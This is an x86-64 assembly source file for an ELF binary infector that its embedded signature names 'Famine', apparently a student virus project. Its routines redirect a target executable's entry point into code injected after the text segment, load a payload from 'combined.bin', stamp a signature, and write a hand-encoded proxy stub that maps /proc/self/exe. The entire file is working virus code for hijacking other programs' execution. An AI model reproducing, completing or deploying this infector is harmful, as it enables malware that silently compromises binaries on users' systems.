bits 64

%include "srcs/elf_struc.s"
%include "srcs/syscall_macros.s"

%define CODE_BUFFER_SIZE 0x1000

extern find_phdr

section .text
    global inject_code


; rdi: <s_elf_info*>    elf_info
; rsi: <8-byte pointer> code_buffer

; rax: <8 bytes>        injected_bytes
inject_code:
    ; rbp: elf_info
    ; rbx: code_buffer
    ; r12: last_phdr
    ; r13: text_phdr
    ; r14: injected_bytes
    ; r15: extra_size_end_file

    push rbp
    push rbx
    push r12
    push r13
    push r14
    push r15

    mov rbp, rdi
    mov rbx, rsi

    ; rdx = dividend % rcx where dividend = rdx << 2^64 + rax
    mov rax, qword \
        [rbp + s_elf_info.file_buffer + s_file_buffer.size]
    xor rdx, rdx
    mov rcx, PAGE_SIZE
    div rcx

    sub rcx, rdx
    mov dword [rbp + s_elf_info.align_padding_len], ecx

    sub rsp, 16     ; allocate on the stack for extra_size
    mov rsi, rsp
    call find_last_phdr
    mov r15, qword [rsi]
    add rsp, 16     ; restore stack
    mov r12, rax

    mov rdi, rbp
    mov rsi, PT_LOAD
    mov rdx, PF_X
    call find_phdr
    mov r13, rax

    mov r10, qword [rbp + s_elf_info.ehdr]
    mov r8, qword [r10 + s_Elf64_Ehdr.e_entry]

    xor r14, r14

    mov r9, qword [r13 + s_Elf64_Phdr.p_vaddr]
    add r9, qword [r13 + s_Elf64_Phdr.p_filesz]
    mov qword [r10 + s_Elf64_Ehdr.e_entry], r9

    mov byte [rbx + r14], 0x52  ; push rdx
    inc r14

    ; call 13 bytes further
    mov byte [rbx + r14], 0xe8
    mov dword [rbx + r14 + 1], 13
    add r14, 5

    mov byte [rbx + r14], 0x5a  ; pop rdx
    inc r14

    sub r8, qword [r10 + s_Elf64_Ehdr.e_entry]

    ; lea rax, [rbx + jmp_offset]
    mov word [rbx + r14], 0x8d48
    mov byte [rbx + r14 + 2], 0x83
    mov dword [rbx + r14 + 3], r8d
    add r14, 7

    ; mov rbx, rax
    mov word [rbx + r14], 0x8948
    mov byte [rbx + r14 + 2], 0xc3
    add r14, 3

    ; jmp rax
    mov word [rbx + r14], 0xe0ff
    add r14, 2

    sub rsp, 16
    mov rax, 0x64656e69626d6f63
    mov qword [rsp], rax
    mov dword [rsp + 8], 0x6e69622e
    mov byte [rsp + 12], 0
    open rsp  ; combined.bin\0
    add rsp, 16

    mov r8, rax
    lea r9, [rbx + r14]
    mov r10, CODE_BUFFER_SIZE
    sub r10, r14

    read r8, r9, r10

    add r14, rax
    close r8

    ; Signature
    mov rax, 0x27287e203e292a28
    mov qword [rbx + r14 + 0x00], rax
    mov rax, 0x2120656e696d6146
    mov qword [rbx + r14 + 0x08], rax
    mov rax, 0x2079422728202927
    mov qword [rbx + r14 + 0x10], rax
    mov rax, 0x6d6e65647a6f636c
    mov qword [rbx + r14 + 0x18], rax
    mov rax, 0x61687720646e6120
    mov qword [rbx + r14 + 0x20], rax
    mov rax, 0x207e2927696d617a
    mov qword [rbx + r14 + 0x28], rax
    mov dword [rbx + r14 + 0x30], 0x292a283c
    add r14, 0x34

    mov rdi, rbp
    mov rsi, qword [r12 + s_Elf64_Phdr.p_offset]
    add rsi, qword [r12 + s_Elf64_Phdr.p_filesz]
    add rsi, r15
    add esi, dword [rbp + s_elf_info.align_padding_len]
    mov rdx, r14
    call inject_proxy_code

    add qword [r13 + s_Elf64_Phdr.p_filesz], rax
    add qword [r13 + s_Elf64_Phdr.p_memsz], rax

    mov rax, r14

    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp

    ret


; rdi: <s_elf_info*>    elf_info
; rsi: <8-byte pointer> extra_size

; rax: <s_Elf64_Phdr*>  last_phdr
find_last_phdr:
    ; rcx: phdr counter
    ; r8 : number of phdrs
    ; r9 : current last_phdr
    ; r10: used to calculate extra_size
    ; r11: rcx * s_phdr_size
    mov rax, 0

    mov r8, qword [rdi + s_elf_info.ehdr]
    movzx r8, word [r8 + s_Elf64_Ehdr.e_phnum]

    mov rcx, 0
    loop_phdrs:
        cmp rcx, r8
        jge end_find_last_phdr

        mov r9, qword [rdi + s_elf_info.phdrs]
        imul r11, rcx, s_Elf64_Phdr_size
        lea r9, [r9 + r11]

        inc rcx

        cmp dword [r9 + s_Elf64_Phdr.p_type], PT_LOAD
        je save_last_phdr

        jmp loop_phdrs

        save_last_phdr:
            mov rax, r9
            jmp loop_phdrs

    end_find_last_phdr:
        mov r10, qword \
            [rdi + s_elf_info.file_buffer + s_file_buffer.size]
        mov qword [rsi], r10
        mov r10, qword [rax + s_Elf64_Phdr.p_offset]
        add r10, qword [rax + s_Elf64_Phdr.p_filesz]
        sub qword [rsi], r10
        ret


; rdi: <s_elf_info*>    elf_info
; rsi: <8 bytes>        stub_offset_in_file
; rdx: <8 bytes>        injected_bytes

; rax: <8 bytes>        proxy_bytes
inject_proxy_code:
    ; rbp: elf_info
    ; rbx: stub_offset_in_file
    ; r12: injected_bytes
    ; r13: proxy_ptr
    ; r14: proxy_bytes
    ; r15: text_end_off

    push rbp
    push rbx
    push r12
    push r13
    push r14
    push r15

    mov rbp, rdi
    mov rbx, rsi
    mov r12, rdx

    mov rdi, rbp
    mov rsi, PT_LOAD
    mov rdx, PF_X
    call find_phdr

    mov r15, qword [rax + s_Elf64_Phdr.p_offset]
    add r15, qword [rax + s_Elf64_Phdr.p_filesz]

    mov r13, qword [rbp + s_elf_info.file_buffer + s_file_buffer.buffer]
    lea r13, [r13 + r15]
    xor r14, r14

    ; lea rbx, [rip - 7]
    mov word [r13 + r14], 0x8d48
    mov byte [r13 + r14 + 2], 0x1d
    mov dword [r13 + r14 + 3], 0xfffffff9
    add r14, 7

    mov byte [r13 + r14], 0x52 ; push rdx
    inc r14

    ;; Fill inject proxy args
    ; mov rdi, offset
    mov word [r13 + r14], 0xbf48
    mov qword [r13 + r14 + 2], rbx
    add r14, 10

    ; mov rsi, length
    mov word [r13 + r14], 0xbe48
    mov qword [r13 + r14 + 2], r12
    add r14, 10

    ; call 3 bytes further
    mov byte [r13 + r14], 0xe8
    mov dword [r13 + r14 + 1], 3
    add r14, 5

    mov byte [r13 + r14], 0x5a ; pop rdx
    inc r14

    mov word [r13 + r14], 0xe0ff ; jmp rax
    add r14, 2

    mov  rax, 0xf38948fd89485355
    mov qword [r13 + r14 + 0x00], rax
    mov  rax, 0x3d8d4800000002b8
    mov qword [r13 + r14 + 0x08], rax
    mov  rax, 0x000000be00000030
    mov qword [r13 + r14 + 0x10], rax
    mov  rax, 0x050f00000000ba00
    mov qword [r13 + r14 + 0x18], rax
    mov  rax, 0x00000009b8c08949
    mov qword [r13 + r14 + 0x20], rax
    mov  rax, 0xde894800000000bf
    mov qword [r13 + r14 + 0x28], rax
    mov  rax, 0x02ba4100000005ba
    mov qword [r13 + r14 + 0x30], rax
    mov  rax, 0x050fe98949000000
    mov qword [r13 + r14 + 0x38], rax
    mov  rax, 0x6f72702f00c35d5b
    mov qword [r13 + r14 + 0x40], rax
    mov  rax, 0x652f666c65732f63
    mov qword [r13 + r14 + 0x48], rax
    mov  word [r13 + r14 + 0x50], 0x6578
    mov  byte [r13 + r14 + 0x52], 0x00
    add r14, 0x53

    mov rax, r14

    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp

    ret
